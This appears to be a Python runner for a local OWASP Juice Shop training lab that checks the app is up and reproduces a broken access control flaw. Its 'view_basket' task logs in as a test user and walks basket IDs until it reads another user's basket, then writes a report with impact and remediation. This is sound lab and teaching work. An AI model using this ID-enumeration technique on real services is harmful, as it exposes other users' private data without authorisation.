#!/usr/bin/env python3
"""Run one OWASP Juice Shop lab task and write a report."""

import os
import sys
from lab_lib import (
    ARTIFACTS, BASE_URL, IMAGE_TAG, capture_screenshot, challenge_state,
    create_user, decode_jwt_payload, login_user, request_json, unwrap,
    wait_for_lab, write_error, write_outputs,
)


def task_baseline():
    status, products_body = request_json("GET", "/api/Products")
    products = unwrap(products_body)
    count = len(products) if isinstance(products, list) else None
    vstatus, vbody = request_json("GET", "/rest/admin/application-version")
    shot = capture_screenshot("homepage.png")
    evidence = {
        "task": "baseline", "base_url": BASE_URL, "image": IMAGE_TAG,
        "homepage": {"screenshot": shot},
        "products": {"status": status, "count": count},
        "version": {"status": vstatus, "body": vbody},
        "passed": status == 200 and vstatus == 200,
    }
    version = vbody.get("version") if isinstance(vbody, dict) else vbody
    lines = [
        "# Juice Shop Lab Report", "", "## Summary", "",
        "- Task: `baseline`",
        "- Image: `%s`" % IMAGE_TAG,
        "- Products endpoint: HTTP `%s` with `%s` products." % (status, count),
        "- Application version: `%s` (HTTP `%s`)." % (version, vstatus),
        "- Home page screenshot: `%s`." % shot, "",
        "## Result", "",
        "The local lab started correctly." if evidence["passed"] else "The local lab check failed. Read the run log.", "",
    ]
    return evidence, "\n".join(lines), evidence["passed"]


def task_view_basket():
    shot = capture_screenshot("homepage.png")
    email, password = create_user()
    token, bid = login_user(email, password)
    data = decode_jwt_payload(token).get("data") or {}
    own_id = data.get("id")
    own_status, own_body = request_json("GET", "/rest/basket/%s" % bid, token=token)
    own = unwrap(own_body)
    if not isinstance(own, dict):
        own = {}
    if own_id is None:
        own_id = own.get("UserId")

    target_id = target_status = None
    target = {}
    for candidate in (1, 2, 3, 4, 5):
        if candidate == bid:
            continue
        status, body = request_json("GET", "/rest/basket/%s" % candidate, token=token)
        item = unwrap(body)
        if status == 200 and isinstance(item, dict) and item.get("id") == candidate:
            target_id, target_status, target = candidate, status, item
            break

    challenge = challenge_state("basketAccessChallenge")
    names = []
    for product in target.get("Products", []) or []:
        if isinstance(product, dict) and product.get("name"):
            names.append(product["name"])
    passed = (
        target_status == 200 and target_id is not None and target_id != bid
        and bool(challenge.get("solved"))
    )
    evidence = {
        "task": "view_basket", "base_url": BASE_URL, "image": IMAGE_TAG, "screenshot": shot,
        "user": {"email": email, "id": own_id, "basket_id": bid},
        "own_basket": {"status": own_status, "id": own.get("id"), "user_id": own.get("UserId")},
        "other_basket": {
            "requested_id": target_id, "status": target_status,
            "id": target.get("id"), "user_id": target.get("UserId"), "products": names,
        },
        "challenge": challenge, "passed": passed,
    }
    result = (
        "The lab reproduced the flaw and the challenge recorded a solve."
        if passed else "The lab did not solve the challenge. Check the run log."
    )
    lines = [
        "# Juice Shop Lab Report: View Basket", "", "## Summary", "",
        "- Task: `view_basket`",
        "- Image: `%s`" % IMAGE_TAG,
        "- Test user ID: `%s`" % own_id,
        "- Test user basket ID: `%s`" % bid,
        "- Requested basket ID: `%s`" % target_id,
        "- Response status: HTTP `%s`" % target_status,
        "- Challenge solved: `%s`" % challenge.get("solved"), "",
        "## Steps", "",
        "1. Register a new user in the local lab.",
        "2. Log in with the new user.",
        "3. Read the user token and the basket ID from the login response.",
        "4. Send `GET /rest/basket/%s` with the user token." % target_id,
        "5. Read the basket of the other user.", "",
        "## Evidence", "",
        "- Own basket owner ID: `%s`" % own.get("UserId"),
        "- Returned basket owner ID: `%s`" % target.get("UserId"),
        "- Returned basket ID: `%s`" % target.get("id"),
        "- Returned products: `%s`" % (", ".join(names) if names else "none"),
        "- Home page screenshot: `%s`" % shot, "",
        "The runner writes raw evidence to `evidence.json`.", "",
        "## Impact", "",
        "The API returns a basket that belongs to another user.",
        "A malicious user can read private basket data.",
        "The leak can show product choices and basket contents.", "",
        "## Remediation", "",
        "- Compare the basket owner with the authenticated user on the server.",
        "- Return HTTP `403` when the basket owner does not match the user.",
        "- Do not trust the numeric basket ID from the client.", "",
        "## Result", "", result, "",
    ]
    return evidence, "\n".join(lines), passed


def main():
    ARTIFACTS.mkdir(parents=True, exist_ok=True)
    task = os.environ.get("LAB_TASK", "baseline").strip().lower()
    try:
        wait_for_lab()
        if task == "baseline":
            evidence, report, passed = task_baseline()
        elif task == "view_basket":
            evidence, report, passed = task_view_basket()
        else:
            raise ValueError("Unknown task: " + task)
        write_outputs(evidence, report)
        print(report)
        return 0 if passed else 1
    except Exception as error:
        write_error(task, error)
        print("The lab task failed: %s: %s" % (type(error).__name__, error))
        return 1


if __name__ == "__main__":
    sys.exit(main())
